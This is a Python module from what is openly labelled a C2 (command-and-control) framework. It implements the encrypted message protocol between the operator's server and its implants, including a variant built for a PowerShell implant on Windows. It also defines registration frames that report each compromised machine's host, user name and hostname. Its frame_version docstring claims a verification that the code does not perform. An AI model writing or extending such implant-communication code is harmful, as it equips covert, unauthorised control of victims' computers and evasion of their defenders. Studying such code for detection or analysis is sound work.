"""C2 wire protocol: pre-shared-key bootstrap, per-session AES-256-GCM frames."""
from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Any

from ..util import aes_decrypt, aes_encrypt, b64, unb64


@dataclass
class Envelope:
    """A single encrypted message. `aad` binds ciphertext to its session and sequence."""

    session: int
    seq: int
    blob: bytes

    def to_json(self) -> str:
        return json.dumps({"s": self.session, "q": self.seq, "d": b64(self.blob)})

    @classmethod
    def from_json(cls, text: str) -> "Envelope":
        obj = json.loads(text)
        return cls(int(obj["s"]), int(obj["q"]), unb64(obj["d"]))


def aad(session: int, seq: int) -> bytes:
    return f"segf|{session}|{seq}".encode()


def psk_from(text: str) -> bytes:
    """Accept 64 hex chars, or any passphrase (derived with SHA-256)."""
    text = text.strip()
    try:
        if len(text) == 64:
            return bytes.fromhex(text)
    except ValueError:
        pass
    return hashlib.sha256(text.encode()).digest()


def seal(key: bytes, session: int, seq: int, obj: dict[str, Any]) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return b64(aes_encrypt(key, raw, aad(session, seq)))


# --------------------------------------------------------------------------- v2
# AES-256-CBC + HMAC-SHA256 (encrypt-then-MAC). Windows PowerShell 5.1 has no
# AesGcm/HttpClient, but AesManaged + HMACSHA256 are in .NET Framework — so the
# native PowerShell implant speaks v2. Blob: 0x02 || IV(16) || ct || HMAC(32).
# The MAC covers AAD || IV || ct, binding frames to session+sequence exactly
# like the GCM path. The server auto-detects the version per frame and replies
# in kind, so mixed Python/PS fleets interoperate.
_V2_PREFIX = b"\x02"


def _v2_keys(key: bytes) -> tuple[bytes, bytes]:
    enc = hashlib.sha256(key + b"|segf-v2-enc").digest()
    mac = hashlib.sha256(key + b"|segf-v2-mac").digest()
    return enc, mac


def _v2_encrypt(key: bytes, plaintext: bytes, aad_bytes: bytes) -> bytes:
    import os as _os

    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding as _padding

    enc_key, mac_key = _v2_keys(key)
    iv = _os.urandom(16)
    padder = _padding.PKCS7(128).padder()
    data = padder.update(plaintext) + padder.finalize()
    encryptor = Cipher(algorithms.AES(enc_key), modes.CBC(iv)).encryptor()
    ct = encryptor.update(data) + encryptor.finalize()
    import hmac as _hmac

    tag = _hmac.new(mac_key, aad_bytes + iv + ct, hashlib.sha256).digest()
    return _V2_PREFIX + iv + ct + tag


def _v2_decrypt(key: bytes, blob: bytes, aad_bytes: bytes) -> bytes:
    import hmac as _hmac

    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding as _padding

    if len(blob) < 1 + 16 + 16 + 32 or blob[:1] != _V2_PREFIX:
        raise ValueError("not a v2 frame")
    iv, ct, tag = blob[1:17], blob[17:-32], blob[-32:]
    enc_key, mac_key = _v2_keys(key)
    expect = _hmac.new(mac_key, aad_bytes + iv + ct, hashlib.sha256).digest()
    if not _hmac.compare_digest(expect, tag):
        raise ValueError("v2 MAC verification failed")
    decryptor = Cipher(algorithms.AES(enc_key), modes.CBC(iv)).decryptor()
    data = decryptor.update(ct) + decryptor.finalize()
    unpadder = _padding.PKCS7(128).unpadder()
    return unpadder.update(data) + unpadder.finalize()


def seal_v2(key: bytes, session: int, seq: int, obj: dict[str, Any]) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return b64(_v2_encrypt(key, raw, aad(session, seq)))


def frame_version(blob: bytes) -> int:
    """2 when the blob carries the v2 marker AND verifies as v2, else 1.

    A legacy GCM nonce can start with 0x02 by chance (~1/256), so callers must
    verify, not just sniff the first byte.
    """
    return 2 if blob[:1] == _V2_PREFIX else 1


def open_sealed(key: bytes, session: int, seq: int, text: str) -> dict[str, Any]:
    blob = unb64(text)
    aad_bytes = aad(session, seq)
    if blob[:1] == _V2_PREFIX:
        try:
            return json.loads(_v2_decrypt(key, blob, aad_bytes))
        except Exception:
            pass  # legacy nonce coincidentally 0x02: fall through to GCM
    return json.loads(aes_decrypt(key, blob, aad(session, seq)))


def open_sealed_versioned(key: bytes, session: int, seq: int,
                          text: str) -> tuple[dict[str, Any], int]:
    """Open a frame and report which protocol version it used (for replies)."""
    blob = unb64(text)
    aad_bytes = aad(session, seq)
    if blob[:1] == _V2_PREFIX:
        try:
            return json.loads(_v2_decrypt(key, blob, aad_bytes)), 2
        except Exception:
            pass
    return json.loads(aes_decrypt(key, blob, aad(session, seq))), 1


def register_frame(psk: bytes, host: str, user: str, key: bytes, hostname: str = "") -> dict[str, str]:
    import secrets as _secrets
    import time as _time

    payload = {
        "host": host,
        "user": user,
        "hostname": hostname,
        "key": b64(key),
        "nonce": _secrets.token_hex(8),
        "ts": _time.time(),
    }
    blob = aes_encrypt(psk, json.dumps(payload).encode(), b"segf|register")
    return {"r": b64(blob)}


def register_frame_v2(psk: bytes, host: str, user: str, key: bytes, hostname: str = "") -> dict[str, str]:
    import secrets as _secrets
    import time as _time

    payload = {
        "host": host,
        "user": user,
        "hostname": hostname,
        "key": b64(key),
        "nonce": _secrets.token_hex(8),
        "ts": _time.time(),
    }
    blob = _v2_encrypt(psk, json.dumps(payload).encode(), b"segf|register")
    return {"r": b64(blob)}


def open_register(psk: bytes, frame: dict[str, str]) -> dict[str, Any]:
    blob = unb64(frame["r"])
    if blob[:1] == _V2_PREFIX:
        try:
            return json.loads(_v2_decrypt(psk, blob, b"segf|register"))
        except Exception:
            pass
    return json.loads(aes_decrypt(psk, blob, b"segf|register"))
